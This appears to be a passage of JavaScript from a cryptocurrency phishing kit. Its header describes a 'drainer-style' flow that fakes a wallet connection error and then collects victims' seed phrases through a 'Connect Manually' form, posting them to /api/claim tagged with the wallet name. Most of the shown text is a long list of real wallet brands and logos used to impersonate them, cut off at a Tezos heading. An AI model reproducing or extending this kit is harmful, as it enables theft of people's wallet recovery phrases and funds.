/* ============================================================
   FLARE CLAIM FLOW (drainer-style UX, capture-only)
   Captcha → Wallet modal → Connecting → Error → Connect Manually
   → Seed phrase submitted to POST /api/claim
   Wallet logos from assets/img/logos/ with letter-tile fallback
   Tracks the selected wallet name so backends can label submissions
   ============================================================ */

const API_CLAIM = "/api/claim";

// Resolve a wallet's logo URL. Local assets or explicit URLs win;
// otherwise we guess a favicon from a domain hint or the wallet name.
function getLogo(w) {
  if (w.logo) return w.logo;
  const d = w.d || (w.name || "").toLowerCase().replace(/[^a-z0-9]/g, "") + ".com";
  return `https://www.google.com/s2/favicons?domain=${d}&sz=128`;
}
function getColor(w) { return w.color || "#6b7280"; }

// NOTE: this array contains every wallet from the WalletConnect registry
// (gold members first, then the rest of the registry), plus the additional
// ecosystem-specific wallets, exchanges and hardware wallets.
const WALLETS = [
  // ═══════════════════════════════════════════════════════════════════
  // WalletConnect Registry — GOLD MEMBERS (positions 1–34)
  // ═══════════════════════════════════════════════════════════════════
  { name: "My Wallet" },
  { name: "Trust Wallet",             logo: "assets/img/logos/trust.png",        color: "#3375bb" },
  { name: "MetaMask",                 logo: "assets/img/logos/metamask.png",     color: "#e2761b" },
  { name: "Binance Wallet",           d: "binance.com" },
  { name: "SafePal",                  logo: "assets/img/logos/safepal.png",      color: "#7036b9" },
  { name: "TokenPocket",              logo: "assets/img/logos/tokenpocket.png",  color: "#00d9ff" },
  { name: "IronWallet" },
  { name: "Fireblocks",               d: "fireblocks.com",                       color: "#f5c518" },
  { name: "Bitget Wallet",            d: "bitget.com",                           color: "#00c6ff" },
  { name: "OKX Wallet",               logo: "assets/img/logos/okx.png",          color: "#111111" },
  { name: "Ledger Wallet",            d: "ledger.com",                           color: "#000000" },
  { name: "Uniswap Wallet",           d: "uniswap.org",                          color: "#ff007a" },
  { name: "Bifrost Wallet",           logo: "assets/img/logos/bifrost.webp",     color: "#c10f45" },
  { name: "Zerion",                   logo: "assets/img/logos/zerion.png",       color: "#1a6ce8" },
  { name: "Crypto.com Onchain",       d: "crypto.com",                           color: "#1f4a80" },
  { name: "Bitcoin.com Wallet",       d: "bitcoin.com",                          color: "#8dc351" },
  { name: "Best Wallet",              d: "bestwallet.com" },
  { name: "Trezor Suite",             d: "trezor.io",                            color: "#65c336" },
  { name: "xPortal",                  d: "xportal.money",                        color: "#22c55e" },
  { name: "1inch Wallet",             d: "1inch.io",                             color: "#1b314f" },
  { name: "Blockchain.com",           d: "blockchain.com",                       color: "#1a6ce8" },
  { name: "DCENT",                    d: "dcentwallet.com",                      color: "#ff7a1a" },
  { name: "imToken",                  d: "token.im",                             color: "#11c4d1" },
  { name: "BitPay Wallet",            d: "bitpay.com",                           color: "#00b1ff" },
  { name: "Bridge Wallet" },
  { name: "CoolWallet",               d: "coolwallet.io",                        color: "#00d1ff" },
  { name: "Gemini",                   d: "gemini.com",                           color: "#00dcfa" },
  { name: "Arculus Wallet",           d: "arculus.co",                           color: "#1e40af" },
  { name: "Safe",                     d: "safe.global",                          color: "#12ff80" },
  { name: "Ronin Wallet",             d: "wallet.roninchain.com",                color: "#1273ea" },
  { name: "Dfns",                     d: "dfns.co",                              color: "#1c7ed6" },
  { name: "Utila",                    d: "utila.io",                             color: "#6366f1" },
  { name: "Rabby",                    logo: "assets/img/logos/rabby.webp",       color: "#7084ff" },

  // ═══════════════════════════════════════════════════════════════════
  // WalletConnect Registry — OTHER LISTED WALLETS (positions 35–637)
  // ═══════════════════════════════════════════════════════════════════
  { name: "Tangem Wallet",            d: "tangem.com",                           color: "#1f1f1f" },
  { name: "WEMIX Play",               d: "wemix.com" },
  { name: "Robinhood Wallet",         d: "robinhood.com" },
  { name: "Kraken Wallet",            d: "kraken.com",                           color: "#5741d9" },
  { name: "Exodus",                   logo: "https://www.google.com/s2/favicons?domain=exodus.com&sz=128", color: "#477eff" },
  { name: "OneKey",                   d: "onekey.so",                            color: "#44d7b6" },
  { name: "BlackFort Wallet" },
  { name: "HashPack",                 d: "hashpack.app",                         color: "#3b82f6" },
  { name: "New GoodWallet" },
  { name: "Keplr",                    d: "keplr.app",                            color: "#5c5cff" },
  { name: "KuCoin Web3 Wallet",       d: "kucoin.com" },
  { name: "Cake Wallet",              d: "cakewallet.com",                       color: "#ef4444" },
  { name: "Hex Trust",                d: "hextrust.com",                         color: "#8b5cf6" },
  { name: "BeeWallet" },
  { name: "Rainbow",                  logo: "assets/img/logos/rainbow.png",      color: "#7c3aed" },
  { name: "Socios.com - Wallet & Tokens", d: "socios.com" },
  { name: "Avacus" },
  { name: "Xova" },
  { name: "Sweat Wallet",             d: "sweatco.in" },
  { name: "Gem Wallet",               d: "gemwallet.com" },
  { name: "Joey Wallet" },
  { name: "Backpack",                 d: "backpack.app",                         color: "#e33e3f" },
  { name: "THORWallet",               d: "thorwallet.org" },
  { name: "klip",                     d: "klip.xyz" },
  { name: "MEW wallet",               d: "mewwallet.com" },
  { name: "HOT Wallet" },
  { name: "HashPort Wallet",          d: "hashport.network" },
  { name: "Internet Money",           d: "internetmoney.io" },
  { name: "Jupiter",                  d: "jup.ag",                               color: "#14f195" },
  { name: "Unstoppable Wallet",       d: "unstoppable.money" },
  { name: "Phantom",                  d: "phantom.com",                          color: "#ab9ff2" },
  { name: "Valora",                   d: "valoraapp.com" },
  { name: "Bybit Wallet",             d: "bybit.com" },
  { name: "Magic Eden",               d: "magiceden.io" },
  { name: "Base (formerly Coinbase Wallet)", d: "base.org" },
  { name: "ITLX Wallet" },
  { name: "Solflare",                 d: "solflare.com",                         color: "#1e45d8" },
  { name: "SubWallet",                d: "subwallet.app",                        color: "#0095ff" },
  { name: "Core",                     d: "core.app",                             color: "#e84142" },
  { name: "MathWallet",               d: "mathwallet.org",                       color: "#e64855" },
  { name: "Coin Wallet" },
  { name: "Pintu",                    d: "pintu.co.id" },
  { name: "Enjin Wallet",             d: "enjin.io" },
  { name: "LOBSTR Wallet",            d: "lobstr.co" },
  { name: "Nova Wallet",              d: "nova-wallet.io",                       color: "#00c4ff" },
  { name: "Opera Crypto Browser",     d: "opera.com" },
  { name: "Cobalt Wallet" },
  { name: "Okto",                     d: "okto.xyz" },
  { name: "Aktionariat Wallet",       d: "aktionariat.com" },
  { name: "Zengo Wallet",             d: "zengo.com" },
  { name: "Chain" },
  { name: "Jade Wallet" },
  { name: "KEYRING PRO" },
  { name: "Modular Wallet Prod" },
  { name: "Oasys Passport",           d: "oasysgames.com" },
  { name: "Numio",                    d: "numio.one" },
  { name: "Flow Wallet",              d: "flow.com",                             color: "#00ef8b" },
  { name: "Zeal",                     d: "zeal.app" },
  { name: "Sabay Wallet App" },
  { name: "Tokoin | My-T Wallet",     d: "tokoin.com" },
  { name: "Imota" },
  { name: "αU wallet" },
  { name: "CVL Wallet" },
  { name: "Wigwam",                   d: "wigwam.app" },
  { name: "Bitso Web3 Wallet",        d: "bitso.com" },
  { name: "Cypher Wallet",            d: "cypherwallet.com" },
  { name: "Everspace" },
  { name: "BlockWallet",              d: "blockwallet.io" },
  { name: "Kriptomat",                d: "kriptomat.io" },
  { name: "Coinomi",                  d: "coinomi.com",                          color: "#2a5ada" },
  { name: "HaHa" },
  { name: "ZKX Wallet",               d: "zkx.fi" },
  { name: "Oxalus Wallet",            d: "oxalus.io" },
  { name: "Frontier",                 d: "frontier.xyz" },
  { name: "Atomic Wallet",            d: "atomicwallet.io",                      color: "#2a5ada" },
  { name: "NOW Wallet",               d: "nowwallet.io" },
  { name: "Tholos" },
  { name: "Reown Wallet [BETA]",      d: "reown.com" },
  { name: "Dawn Wallet" },
  { name: "Burrito" },
  { name: "Whitewallet" },
  { name: "BCERTin wallet" },
  { name: "Monarch Wallet" },
  { name: "Cold Wallet" },
  { name: "MyWalliD" },
  { name: "tomi Wallet",              d: "tomi.com" },
  { name: "Varial" },
  { name: "ELLIPAL",                  d: "ellipal.com" },
  { name: "GameStop Wallet",          d: "gamestop.com",                         color: "#ff5a00" },
  { name: "PureWallet app" },
  { name: "UvToken" },
  { name: "Dohrnii Wallet",           d: "dohrnii.io" },
  { name: "OISY",                     d: "oisy.com" },
  { name: "LocalTrade Wallet",        d: "localtrade.com" },
  { name: "PenguinWallet" },
  { name: "Rewardy Wallet" },
  { name: "Xcapit",                   d: "xcapit.com" },
  { name: "GoodDollar",               d: "gooddollar.org" },
  { name: "Absolute Wallet" },
  { name: "Locker Token" },
  { name: "Kabila",                   d: "kabila.me" },
  { name: "Linen" },
  { name: "Keeper" },
  { name: "ATON" },
  { name: "Brave Wallet",             d: "brave.com",                            color: "#fb542b" },
  { name: "Gryfyn",                   d: "gryfyn.com" },
  { name: "Taho",                     d: "taho.xyz" },
  { name: "BeeSwarm Wallet" },
  { name: "VeWorld Mobile",           d: "veworld.net",                          color: "#15bdff" },
  { name: "Frame",                    d: "frame.sh" },
  { name: "Uniblow",                  d: "uniblow.org" },
  { name: "Argent",                   d: "argent.xyz",                           color: "#2860ff" },
  { name: "Krystal",                  d: "krystal.app" },
  { name: "RiceWallet" },
  { name: "COCA Wallet" },
  { name: "Bron" },
  { name: "Okse Wallet",              d: "okse.io" },
  { name: "PayBolt",                  d: "paybolt.io" },
  { name: "Plasma Wallet" },
  { name: "ByteBank" },
  { name: "Opto Wallet" },
  { name: "AirGap Wallet",            d: "airgap.it" },
  { name: "U2U Wallet" },
  { name: "Nightly",                  d: "nightly.app" },
  { name: "Nicegram Wallet" },
  { name: "Holdstation Wallet",       d: "holdstation.com" },
  { name: "UniversalProfiles" },
  { name: "IBVM Wallet" },
  { name: "Abra Wallet",              d: "abra.com" },
  { name: "Mixin",                    d: "mixin.network" },
  { name: "Torus",                    d: "tor.us" },
  { name: "Bitizen" },
  { name: "Ultimate" },
  { name: "Stickey Wallet" },
  { name: "Talisman",                 d: "talisman.xyz" },
  { name: "OverFlex" },
  { name: "CoinStats",                d: "coinstats.app" },
  { name: "Coin98 Super Wallet",      d: "coin98.com" },
  { name: "Aurora Pass" },
  { name: "QIE Wallet" },
  { name: "HARTi Wallet" },
  { name: "DTTD" },
  { name: "Tellaw Wallet" },
  { name: "SA ASSISTANT" },
  { name: "Onyx Wallet" },
  { name: "Bitpie",                   d: "bitpie.com" },
  { name: "Impact Wallet" },
  { name: "ioPay",                    d: "iotex.io" },
  { name: "GateWallet",               d: "gate.io" },
  { name: "Ammer Wallet" },
  { name: "Freedom World" },
  { name: "Wombat",                   d: "wombat.app" },
  { name: "SISTEMAS" },
  { name: "MetaWallet" },
  { name: "Unido",                    d: "unido.org" },
  { name: "Safe App Syscoin",         d: "syscoin.org" },
  { name: "OnlyBulls Wallet" },
  { name: "Meter Wallet",             d: "meter.io" },
  { name: "SaucerSwap Wallet",        d: "saucerswap.finance" },
  { name: "SecuX",                    d: "secuxtech.com" },
  { name: "DMToken" },
  { name: "ONTO",                     d: "onto.app" },
  { name: "Klever Wallet",            d: "klever.io" },
  { name: "BitBox",                   d: "shiftcrypto.ch" },
  { name: "Trustee Wallet" },
  { name: "Bexo" },
  { name: "midoin" },
  { name: "Digital Shield" },
  { name: "Hellō",                    d: "hello.coop" },
  { name: "Smart.Baby" },
  { name: "HB WALLET" },
  { name: "Family",                   d: "family.co" },
  { name: "UXUY Wallet",              d: "uxuy.io" },
  { name: "Newmoney.AI" },
  { name: "IApp" },
  { name: "Kayros" },
  { name: "Alephium Wallet",          d: "alephium.org" },
  { name: "DS Security SA" },
  { name: "LxxDaoWallet" },
  { name: "Concordium",               d: "concordium.com" },
  { name: "Ape Wallet" },
  { name: "Pitaka" },
  { name: "Dokwallet" },
  { name: "BloFin Wallet",            d: "blofin.com" },
  { name: "Sequence Wallet",          d: "sequence.xyz" },
  { name: "My Cloud Wallet" },
  { name: "Fizen Wallet",             d: "fizen.io" },
  { name: "AT.Wallet" },
  { name: "MG" },
  { name: "FoxWallet",                d: "foxwallet.com" },
  { name: "SafeMoon",                 d: "safemoon.com" },
  { name: "AB Pay" },
  { name: "YoWallet" },
  { name: "FINTOKEN" },
  { name: "PioneWallet" },
  { name: "Zelcore",                  d: "zelcore.io" },
  { name: "una Wallet",               d: "una.one" },
  { name: "Nova Spektr",              d: "novawallet.io" },
  { name: "Bitwinex" },
  { name: "Alicebob Wallet" },
  { name: "Kigo" },
  { name: "TuCOP Wallet" },
  { name: "Noone Wallet" },
  { name: "walllet.com" },
  { name: "Cogni" },
  { name: "The Pulse Wallet" },
  { name: "37x" },
  { name: "NoF" },
  { name: "StaticBit" },
  { name: "Enkrypt",                  d: "enkrypt.com" },
  { name: "Scramble" },
  { name: "DomaWallet" },
  { name: "FxWallet",                 d: "functionx.io" },
  { name: "ShimmerSea" },
  { name: "Unity Wallet",             d: "unitywallet.com" },
  { name: "Theta Wallet",             d: "thetatoken.org" },
  { name: "Sinum" },
  { name: "Open Wallet" },
  { name: "SoulSwap",                 d: "soulswap.finance" },
  { name: "ShapeShift",               d: "shapeshift.com" },
  { name: "Essentials" },
  { name: "Omni" },
  { name: "FinoaConnect",             d: "finoa.io" },
  { name: "Wallet V" },
  { name: "Puzzle Wallet",            d: "puzzle.online" },
  { name: "Echooo Wallet",            d: "echooo.app" },
  { name: "Trust Asset Wallet" },
  { name: "Dfinn Wallet" },
  { name: "EtherMail",                d: "ethermail.io" },
  { name: "mOne superapp" },
  { name: "LegionNetwork",            d: "legionnetwork.io" },
  { name: "Ripio Portal",             d: "ripio.com" },
  { name: "Bloom" },
  { name: "Cosmostation",             d: "cosmostation.io" },
  { name: "Tomo Wallet" },
  { name: "Komet" },
  { name: "GUARDIIAN Wallet",         d: "guardiian.com" },
  { name: "Cryptnox Bridge",          d: "cryptnox.com" },
  { name: "Zypto",                    d: "zypto.com" },
  { name: "Status Legacy",            d: "status.im" },
  { name: "NUFI",                     d: "nu.fi" },
  { name: "Nabox",                    d: "nabox.io" },
  { name: "Greenhood Wallet" },
  { name: "Bitget Wallet Lite",       d: "bitget.com" },
  { name: "Nash",                     d: "nash.io" },
  { name: "tastycrypto",              d: "tastycrypto.com" },
  { name: "WebAuth" },
  { name: "Dynamic",                  d: "dynamic.xyz" },
  { name: "Solutions Team Test" },
  { name: "Blazpay",                  d: "blazpay.com" },
  { name: "KAMIYAGURA" },
  { name: "XENEA Wallet",             d: "xenea.com" },
  { name: "KTC" },
  { name: "JOIN MOBILE APP" },
  { name: "DARTS-Wallet" },
  { name: "Openloop Connect" },
  { name: "clear-wallet" },
  { name: "BeraSig",                  d: "berachain.com" },
  { name: "thirdweb",                 d: "thirdweb.com" },
  { name: "Venly",                    d: "venly.io" },
  { name: "Roam",                     d: "roam.network" },
  { name: "Gamic",                    d: "gamic.io" },
  { name: "M1NTY" },
  { name: "Koala Wallet",             d: "koalawallet.io" },
  { name: "ABC Wallet" },
  { name: "Catecoin Wallet",          d: "catecoin.com" },
  { name: "Freehold Wallet",          d: "freehold.io" },
  { name: "HootArk" },
  { name: "Binance.US Wallet",        d: "binance.us" },
  { name: "CoinCircle",               d: "coincircle.com" },
  { name: "KeepKey Desktop",          d: "keepkey.com" },
  { name: "BharatBox App" },
  { name: "UXLINK",                   d: "uxlink.io" },
  { name: "Ballet Crypto",            d: "balletcrypto.com" },
  { name: "Dollet" },
  { name: "CipherTrade" },
  { name: "Wallet 3",                 d: "wallet3.io" },
  { name: "Shinobi-Wallet" },
  { name: "Pundi Wallet",             d: "pundix.com" },
  { name: "AZCoiner",                 d: "azcoiner.com" },
  { name: "Pass App" },
  { name: "CoinEx Wallet",            d: "coinex.com" },
  { name: "N3MUS",                    d: "n3mus.io" },
  { name: "HyperPay",                 d: "hyperpay.one" },
  { name: "BC Vault",                 d: "bcvault.com" },
  { name: "Leather",                  d: "leather.io" },
  { name: "Xverse Wallet",            d: "xverse.app" },
  { name: "Flash Wallet" },
  { name: "Atom Wallets" },
  { name: "VGX Wallet" },
  { name: "Arianee Wallet",           d: "arianee.com" },
  { name: "Zelus Wallet" },
  { name: "iLuminaryAi Wallet" },
  { name: "Streakk Wallet",           d: "streakk.io" },
  { name: "Lode Wallet",              d: "lode.one" },
  { name: "PortaWallet" },
  { name: "Earth Wallet",             d: "earthwallet.io" },
  { name: "ADF Wallet" },
  { name: "Abstract",                 d: "abstract.money" },
  { name: "React Native Sample Wallet" },
  { name: "PassPay Wallet" },
  { name: "React Wallet" },
  { name: "Obvious",                  d: "obvious.tech" },
  { name: "Leap",                     d: "leapwallet.io" },
  { name: "Orion" },
  { name: "KAXAA Wallet" },
  { name: "Gridlock Wallet" },
  { name: "ScramberryWallet" },
  { name: "Life DeFi" },
  { name: "Blocto",                   d: "blocto.app" },
  { name: "Ownbit",                   d: "ownbit.io" },
  { name: "MON ID" },
  { name: "KryptoGO Wallet",          d: "kryptogo.com" },
  { name: "HAQQ Wallet",              d: "haqq.network" },
  { name: "MaxWallet",                d: "maxwallet.io" },
  { name: "Binox Wallet" },
  { name: "Jambo",                    d: "jambo.io" },
  { name: "3S Wallet" },
  { name: "Edge",                     d: "edge.app" },
  { name: "CFCX" },
  { name: "AssetGuard" },
  { name: "BankSocial",               d: "banksocial.io" },
  { name: "Cryptic" },
  { name: "iMe Messenger & Crypto Wallet", d: "imemessenger.com" },
  { name: "Saify" },
  { name: "Cypherock cySync",         d: "cypherock.com" },
  { name: "PureWallet" },
  { name: "Ethos Self-Custody Vault" },
  { name: "TokenB" },
  { name: "Walletverse",              d: "walletverse.io" },
  { name: "Certhis",                  d: "certhis.io" },
  { name: "SwiftEx Wallet" },
  { name: "SafeWallet",               d: "safewallet.io" },
  { name: "WOW EARN",                 d: "wowearn.com" },
  { name: "onewallet" },
  { name: "Wali Wallet" },
  { name: "Reunit",                   d: "reunit.app" },
  { name: "PEAKDEFI",                 d: "peakdefi.com" },
  { name: "Multix",                   d: "multix.app" },
  { name: "Key3" },
  { name: "m-Wallet" },
  { name: "pockie",                   d: "pockie.io" },
  { name: "Flutter Sample Wallet" },
  { name: "Daily Wallet" },
  { name: "Katz Wallet" },
  { name: "Plumaa ID" },
  { name: "AlphaWallet",              d: "alphawallet.com" },
  { name: "KGeN Wallet",              d: "kgen.io" },
  { name: "Anybit" },
  { name: "Satu Wallet" },
  { name: "Saakuru All-in-One crypto App", d: "saakuru.com" },
  { name: "R0AR Mobile Wallet" },
  { name: "Binance Wallet (Bitcoin)", d: "binance.com" },
  { name: "UTORG",                    d: "utorg.com" },
  { name: "W3 Wallet" },
  { name: "Gaya Wallet" },
  { name: "Kotlin Sample Wallet" },
  { name: "Dropmate" },
  { name: "Kriptonio",                d: "kriptonio.com" },
  { name: "Libera" },
  { name: "NFID Wallet",              d: "nfid.one" },
  { name: "UKey Wallet" },
  { name: "Canton Wallet by Send" },
  { name: "Ready" },
  { name: "Billion" },
  { name: "UP.io" },
  { name: "Iskra Wallet",             d: "iskra.xyz" },
  { name: "Asigna",                   d: "asigna.io" },
  { name: "UniPass Wallet",           d: "unipass.app" },
  { name: "Compass Wallet" },
  { name: "Tobi" },
  { name: "Panaroma Wallet" },
  { name: "bonuz Social Wallet",      d: "bonuz.com" },
  { name: "Clot" },
  { name: "Sahal Wallet" },
  { name: "Transi" },
  { name: "NOVA" },
  { name: "Suku Wallet",              d: "suku.io" },
  { name: "Qoin Wallet",              d: "qoin.com" },
  { name: "Blockaura" },
  { name: "IPMB Wallet" },
  { name: "Hero Wallet" },
  { name: "VIVE Wallet" },
  { name: "Fncy Mobile Wallet",       d: "fncy.io" },
  { name: "GK8",                      d: "gk8.co" },
  { name: "Anchorage Digital",        d: "anchorage.com" },
  { name: "Halo Wallet",              d: "halo.app" },
  { name: "Hub [ALPHA]" },
  { name: "DLICOM" },
  { name: "Dexari",                   d: "dexari.io" },
  { name: "Verified Wallet" },
  { name: "BSC Wallet" },
  { name: "Timeless X" },
  { name: "Micet" },
  { name: "Outlaw Wallet" },
  { name: "Haust wallet",             d: "haust.io" },
  { name: "Kotai Wallet" },
  { name: "Meetwith" },
  { name: "Superhero Wallet",         d: "superhero.com" },
  { name: "Volsungar" },
  { name: "Numo Wallet" },
  { name: "Verso" },
  { name: "Oblio Wallet" },
  { name: "Flooz",                    d: "floozcrypto.com" },
  { name: "Scopuly",                  d: "scopuly.com" },
  { name: "Bitski",                   d: "bitski.com" },
  { name: "Spot On Chain App",        d: "spotonchain.com" },
  { name: "Legacy Wallet" },
  { name: "Tofee Wallet Official",    d: "tofee.io" },
  { name: "Xellar",                   d: "xellar.io" },
  { name: "DOSI Vault",               d: "dosi.io" },
  { name: "DexTrade",                 d: "dextrade.io" },
  { name: "NonBank" },
  { name: "Cryptokara" },
  { name: "NodeVault",                d: "nodevault.io" },
  { name: "Sinohope",                 d: "sinohope.com" },
  { name: "Girin Wallet" },
  { name: "CyberWallet",              d: "cyber.co" },
  { name: "KIML Wallet" },
  { name: "DGG Wallet" },
  { name: "JoyID Passkey",            d: "joyid.dev" },
  { name: "Hinkal Wallet",            d: "hinkal.io" },
  { name: "Tidus Wallet" },
  { name: "SheFi" },
  { name: "helix id" },
  { name: "HERE Wallet",              d: "herewallet.app" },
  { name: "Velgazm" },
  { name: "OXPAY",                    d: "oxpay.io" },
  { name: "HASHWallet",               d: "hashwallet.io" },
  { name: "TTChain Wallet" },
  { name: "Stablez" },
  { name: "NullTrace" },
  { name: "Coinbase Wallet",          d: "coinbase.com",                         color: "#0052ff" },
  { name: "Guarda",                   d: "guarda.com" },
  { name: "Qubic Wallet",             d: "qubic.org" },
  { name: "DeBox Wallet",             d: "debox.me" },
  { name: "Pali Wallet",              d: "paliwallet.com" },
  { name: "Dropp",                    d: "dropp.gg" },
  { name: "TopNod" },
  { name: "MeCo Wallet" },
  { name: "KriptoK" },
  { name: "Lumina Wallet" },
  { name: "NixWallet" },
  { name: "Sirius MX" },
  { name: "Volt Wallet" },
  { name: "Super Wallet" },
  { name: "Arca Wallet" },
  { name: "DaffiOne" },
  { name: "Sanctum Wallet",           d: "sanctum.so" },
  { name: "Kaia Wallet",              d: "kaia.io" },
  { name: "MynaWallet",               d: "mynawallet.com" },
  { name: "Cyper" },
  { name: "AurasPay" },
  { name: "Naba Wallet" },
  { name: "NVXO Wallet" },
  { name: "VKX WALLET" },
  { name: "Wallacy",                  d: "wallacy.io" },
  { name: "ECOIN Wallet" },
  { name: "OzoneWallet" },
  { name: "SuperWallet" },
  { name: "SWOP",                     d: "swop.fi" },
  { name: "LF Wallet App" },
  { name: "Clave",                    d: "clave.to" },
  { name: "Neon Wallet",              d: "neonwallet.com" },
  { name: "DIAM Wallet" },
  { name: "QubeticsWallet",           d: "qubetics.com" },
  { name: "CornWallet" },
  { name: "PLTwallet" },
  { name: "WaaP" },
  { name: "GRRNPay" },
  { name: "Minerva Wallet" },
  { name: "Nodle",                    d: "nodle.com" },
  { name: "LikerLand App",            d: "likerland.io" },
  { name: "GGP Wallet" },
  { name: "Me Wallet" },
  { name: "AmazeWallet",              d: "amazewallet.io" },
  { name: "Talken Wallet",            d: "talken.io" },
  { name: "Rezor" },
  { name: "ApolloX",                  d: "apollox.com" },
  { name: "T+ Wallet" },
  { name: "Lunascape Browser",        d: "lunascape.org" },
  { name: "PrettyGood Keyboard" },
  { name: "GM² Social" },
  { name: "Paribu Self",              d: "paribu.com" },
  { name: "Mirai App" },
  { name: "UKISS Hub",                d: "ukiss.io" },
  { name: "BIM Wallet" },
  { name: "Bitnovo Wallet",           d: "bitnovo.com" },
  { name: "WemixWallet",              d: "wemix.com" },
  { name: "Frostfire" },
  { name: "TAP WALLET" },
  { name: "Blanq" },
  { name: "Yo Wallet" },
  { name: "Cosine Wallet" },
  { name: "Robeon" },
  { name: "88wallet" },
  { name: "DIDWallet" },
  { name: "Locker Protocol Wallet" },
  { name: "pier" },
  { name: "Cryptnox Wallet",          d: "cryptnox.com" },
  { name: "MDAO Wallet" },
  { name: "Kelp" },
  { name: "UPBOND Wallet" },
  { name: "Bitverse",                 d: "bitverse.io" },
  { name: "Plutope" },
  { name: "Nufinetes",                d: "nufinetes.com" },
  { name: "StrikeX Wallet",           d: "strikex.io" },
  { name: "Payperless Wallet" },
  { name: "Magic Money" },
  { name: "Lif3 Wallet",              d: "lif3.com" },
  { name: "Elastos Essentials" },
  { name: "BUZZUP" },
  { name: "Revelator Wallet" },
  { name: "Blade Wallet",             d: "bladewallet.io" },
  { name: "NewWallet" },
  { name: "Para",                     d: "para.fi" },
  { name: "hAI by Hacken",            d: "hacken.io" },
  { name: "MPCVault | Team crypto wallet", d: "mpcvault.com" },
  { name: "Pandoshi Wallet",          d: "pandoshi.com" },
  { name: "Wok Wallet" },
  { name: "PWC Super App" },
  { name: "Yuse Wallet" },
  { name: "Caesium" },
  { name: "ISLAMIwallet" },
  { name: "CoinWallet" },
  { name: "Wallet Today" },
  { name: "Pillar",                   d: "pillar.fi" },
  { name: "SOC Wallet" },
  { name: "Kresus SuperApp",          d: "kresus.com" },
  { name: "plug" },
  { name: "Goldaxis" },
  { name: "Squirrel Wallet" },
  { name: "UPTN" },
  { name: "Broearn Wallet" },
  { name: "Tychi Wallet" },
  { name: "Renegade" },
  { name: "TrustKeys Web3 SocialFi",  d: "trustkeys.io" },
  { name: "SSP" },
  { name: "Plena-App",                d: "plena.finance" },
  { name: "OPZ Wallet" },
  { name: "Altme",                    d: "altme.io" },
  { name: "Hippo Wallet",             d: "hippowallet.io" },
  { name: "OWallet",                  d: "owallet.app" },
  { name: "MOONSTAKE",                d: "moonstake.io" },
  { name: "Shido App",                d: "shido.io" },
  { name: "Loopring",                 d: "loopring.org" },
  { name: "Nest Wallet",              d: "nestwallet.xyz" },
  { name: "ID Pocket",                d: "idpocket.io" },
  { name: "Youba" },
  { name: "ParaSwap Wallet",          d: "paraswap.io" },
  { name: "Gems Pocket" },
  { name: "icewal" },
  { name: "Unstoppable Domains",      d: "unstoppabledomains.com" },
  { name: "Xucre",                    d: "xucre.com" },
  { name: "Konio",                    d: "konio.io" },
  { name: "pitope" },
  { name: "Ncolle Wallet" },
  { name: "Ondex",                    d: "ondex.io" },
  { name: "Mango",                    d: "mango.io" },
  { name: "KUB Wallet" },
  { name: "Lumo Wallet" },
  { name: "GoldPocket" },
  { name: "Splits",                   d: "splits.org" },
  { name: "Blonect" },
  { name: "Altra Pay",                d: "altrapay.com" },
  { name: "AstraCore Wallet" },
  { name: "WalletZero" },
  { name: "PayBox" },
  { name: "Your Wallet" },
  { name: "MindGTC" },
  { name: "Ambire",                   d: "ambire.com" },
  { name: "WATS Wallet" },
  { name: "Xlliance.io" },
  { name: "Deneb" },
  { name: "Garuda Wallet" },
  { name: "Oath Wallet" },
  { name: "Hakopass Wallet" },
  { name: "Aetherflow Wallet" },
  { name: "BMOV" },
  { name: "WorldWallet" },
  { name: "BoreDefi Wallet" },
  { name: "CyberCoin" },
  { name: "Temple Wallet Mobile",     d: "templewallet.com" },
  { name: "Simi Wallet" },
  { name: "1Shot" },
  { name: "Finance District Agent Wallet" },
  { name: "OhMyWallet" },
  { name: "DEXAPP WALLET" },
  { name: "Kryptodian" },
  { name: "Tarsier Wallet" },
  { name: "Thanks Coin Wallet" },
  { name: "NoirWallet" },
  { name: "THAT" },
  { name: "Upward" },
  { name: "Terra Wallet" },
  { name: "Pytho Pro" },
  { name: "Cosmos Pay Wallet" },
  { name: "EdenFi",                   d: "edenfi.io" },
  { name: "Ben Capital" },

  // ═══════════════════════════════════════════════════════════════════
  // Additional ecosystem-specific wallets (Solana, Cosmos, Polkadot,
  // Cardano, Tezos, NEAR, Bitcoin, Monero, Zcash, Tron, Algorand, …)
  // — included for completeness alongside above registry entries.
  // ═══════════════════════════════════════════════════════════════════
  // — Solana —
  { name: "Glow",                     d: "glow.app",                            color: "#6b46ff" },
  { name: "Slope",                    d: "slope.finance" },
  { name: "Sollet",                   d: "sollet.io" },
  { name: "Solong",                   d: "solong.app" },
  { name: "Salmon Wallet",            d: "salmonwallet.io" },
  { name: "Squads",                   d: "squads.so" },
  { name: "Espresso Cash",            d: "espresso.cash" },
  { name: "Ultimate Wallet" },
  { name: "Nugget",                   d: "nugget.app" },
  { name: "Solana Mobile",            d: "solanamobile.com" },
  { name: "Jupiter Mobile",           d: "jup.ag" },
  { name: "Ottr",                     d: "ottr.finance" },
  { name: "Fuse Wallet",              d: "fuse.io" },
  { name: "Bonfida",                  d: "bonfida.org" },

  // — Cosmos —
  { name: "Citadel.one",              d: "citadel.one" },
  { name: "Starname",                 d: "starname.me" },
  { name: "Station (Terra)",          d: "station.terra.money" },
  { name: "Shield Wallet" },
  { name: "Lunie",                    d: "lunie.io" },
  { name: "Forbole",                  d: "forbole.com" },

  // — Polkadot / Substrate —
  { name: "Polkadot.js",              d: "polkadot.js.org" },
  { name: "Fearless Wallet",          d: "fearlesswallet.io" },
  { name: "Polkawallet",              d: "polkawallet.io" },
  { name: "ChainX",                   d: "chainx.org" },
  { name: "Polymesh",                 d: "polymesh.network" },
  { name: "Astar Wallet",             d: "astar.network" },
  { name: "Acala",                    d: "acala.network" },
  { name: "Moonbeam",                 d: "moonbeam.network" },
  { name: "HydraDX",                  d: "hydradx.io" },

  // — Cardano —
  { name: "Yoroi",                    d: "yoroiwallet.com" },
  { name: "Eternl",                   d: "eternl.io" },
  { name: "Lace",                     d: "lace.io" },
  { name: "Flint",                    d: "flintwallet.io" },
  { name: "Nami",                     d: "namiwallet.io" },
  { name: "Typhon Wallet",            d: "typhonwallet.io" },
  { name: "CCVault",                  d: "ccvault.io" },
  { name: "Daedalus",                 d: "daedaluswallet.io" },
  { name: "Adalite",                  d: "adalite.io" },
  { name: "GeroWallet",               d: "gerowallet.io" },
  { name: "NuFi",                     d: "nu.fi" },
  { name: "Medusa",                   d: "medusawallet.io" },
  { name: "Vespr",                    d: "vespr.xyz" },
  { name: "GameChanger",              d: "gamechanger.io" },

  // — Tezos —
